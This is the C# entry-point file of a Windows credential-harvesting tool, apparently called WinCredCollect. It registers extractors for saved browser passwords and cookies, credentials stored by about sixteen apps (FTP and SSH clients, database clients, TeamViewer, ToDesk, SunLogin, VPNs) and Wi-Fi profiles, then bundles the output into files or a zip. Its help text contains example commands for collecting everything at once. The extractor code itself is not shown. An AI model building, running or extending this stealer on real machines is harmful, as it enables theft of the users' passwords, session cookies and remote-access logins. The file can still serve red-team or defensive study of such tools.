using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using WinCredCollect.Apps;
using WinCredCollect.Browser;
using WinCredCollect.Browser.Chromium;
using WinCredCollect.Browser.Firefox;
using WinCredCollect.Core;
using WinCredCollect.IO;
using WinCredCollect.Wifi;

namespace WinCredCollect
{
    internal static class Program
    {
        private static int Main(string[] args)
        {
            if (args.Length == 0 || args[0] == "-h" || args[0] == "--help" || args[0] == "help")
            {
                PrintHelp();
                return 0;
            }

            var cmd = args[0].ToLowerInvariant();
            var opts = ParseOpts(args.Skip(1).ToArray());
            Log.Verbose = opts.ContainsKey("verbose") || opts.ContainsKey("v");

            string outDir = opts.ContainsKey("out") ? opts["out"] : Path.Combine(Directory.GetCurrentDirectory(), "output");
            string format = opts.ContainsKey("format") ? opts["format"] : "json";
            bool zip = opts.ContainsKey("zip");

            var collector = new Collector();
            switch (cmd)
            {
                case "list":
                    RegisterAll(collector, null, null);
                    foreach (var ex in collector.All)
                        Console.WriteLine("{0}\t{1}", ex.Name, ex.CanRun() ? "present" : "absent");
                    return 0;

                case "browser":
                    RegisterBrowsers(collector, Split(opts, "name"), Split(opts, "category"));
                    break;

                case "apps":
                    RegisterApps(collector, Split(opts, "name"));
                    break;

                case "wifi":
                    collector.Register(new WifiExtractor());
                    break;

                case "all":
                    RegisterAll(collector, Split(opts, "name"), Split(opts, "category"));
                    break;

                default:
                    Console.Error.WriteLine("Unknown command: {0}", cmd);
                    PrintHelp();
                    return 1;
            }

            var filter = Split(opts, "name");
            var results = collector.Run(filter);
            Directory.CreateDirectory(outDir);
            OutputWriter.WriteResults(outDir, results, format, zip);

            int ok = results.Count(r => r.Success);
            int fail = results.Count(r => !r.Success);
            Log.Info("done: {0} ok, {1} failed, out={2}", ok, fail, outDir);
            return fail > 0 && ok == 0 ? 2 : 0;
        }

        private static void RegisterAll(Collector c, string[] names, string[] categories)
        {
            RegisterBrowsers(c, names, categories);
            RegisterApps(c, names);
            if (names == null || names.Length == 0 || names.Any(n => string.Equals(n, "wifi", StringComparison.OrdinalIgnoreCase)))
                c.Register(new WifiExtractor());
        }

        private static void RegisterBrowsers(Collector c, string[] names, string[] categories)
        {
            foreach (var cfg in BrowserRegistry.All)
            {
                if (names != null && names.Length > 0 &&
                    !names.Any(n => string.Equals(n, cfg.Key, StringComparison.OrdinalIgnoreCase) ||
                                    string.Equals(n, "browser:" + cfg.Key, StringComparison.OrdinalIgnoreCase)))
                    continue;

                if (cfg.Engine == BrowserEngine.Firefox)
                    c.Register(new FirefoxBrowserExtractor(cfg, categories));
                else
                    c.Register(new ChromiumBrowserExtractor(cfg, categories));
            }
        }

        private static void RegisterApps(Collector c, string[] names)
        {
            IExtractor[] apps =
            {
                new WinScpExtractor(),
                new FileZillaExtractor(),
                new NavicatExtractor(),
                new DBeaverExtractor(),
                new HeidiSqlExtractor(),
                new MobaXtermExtractor(),
                new SqlyogExtractor(),
                new SecureCrtExtractor(),
                new XmanagerExtractor(),
                new FinalShellExtractor(),
                new NeteaseCloudMusicExtractor(),
                new VpnExtractor(),
                new PlsqlDeveloperExtractor(),
                new TeamViewerExtractor(),
                new ToDeskExtractor(),
                new SunLoginExtractor(),
            };
            foreach (var a in apps)
            {
                if (names != null && names.Length > 0 &&
                    !names.Any(n => string.Equals(n, a.Name, StringComparison.OrdinalIgnoreCase)))
                    continue;
                c.Register(a);
            }
        }

        private static string[] Split(Dictionary<string, string> opts, string key)
        {
            if (!opts.ContainsKey(key) || string.IsNullOrWhiteSpace(opts[key])) return null;
            return opts[key].Split(new[] { ',', ';' }, StringSplitOptions.RemoveEmptyEntries)
                .Select(s => s.Trim()).Where(s => s.Length > 0).ToArray();
        }

        private static Dictionary<string, string> ParseOpts(string[] args)
        {
            var d = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            for (int i = 0; i < args.Length; i++)
            {
                var a = args[i];
                if (!a.StartsWith("-")) continue;
                var key = a.TrimStart('-');
                string val = "true";
                if (i + 1 < args.Length && !args[i + 1].StartsWith("-"))
                {
                    val = args[++i];
                }
                // support --out=dir
                var eq = key.IndexOf('=');
                if (eq > 0)
                {
                    val = key.Substring(eq + 1);
                    key = key.Substring(0, eq);
                }
                d[key] = val;
            }
            return d;
        }

        private static void PrintHelp()
        {
            Console.WriteLine(@"WinCredCollect — Windows credential collection (authorized security research only)

Usage:
  WinCredCollect.exe <command> [options]

Commands:
  all                 browsers + apps + wifi
  browser             Chromium / Firefox data
  apps                third-party application credentials
  wifi                WLAN profiles
  list                list modules and presence

Options:
  --out <dir>         output directory (default: ./output)
  --format json|csv   output format (default: json)
  --zip               also write a zip archive
  --name a,b          filter module / browser keys
  --category password,cookie,bookmark,history
  -v, --verbose       debug logs

Examples:
  WinCredCollect.exe all --out C:\temp\creds --zip
  WinCredCollect.exe browser --name chrome,edge --category password,cookie
  WinCredCollect.exe apps --name winscp,navicat
  WinCredCollect.exe wifi");
        }
    }
}
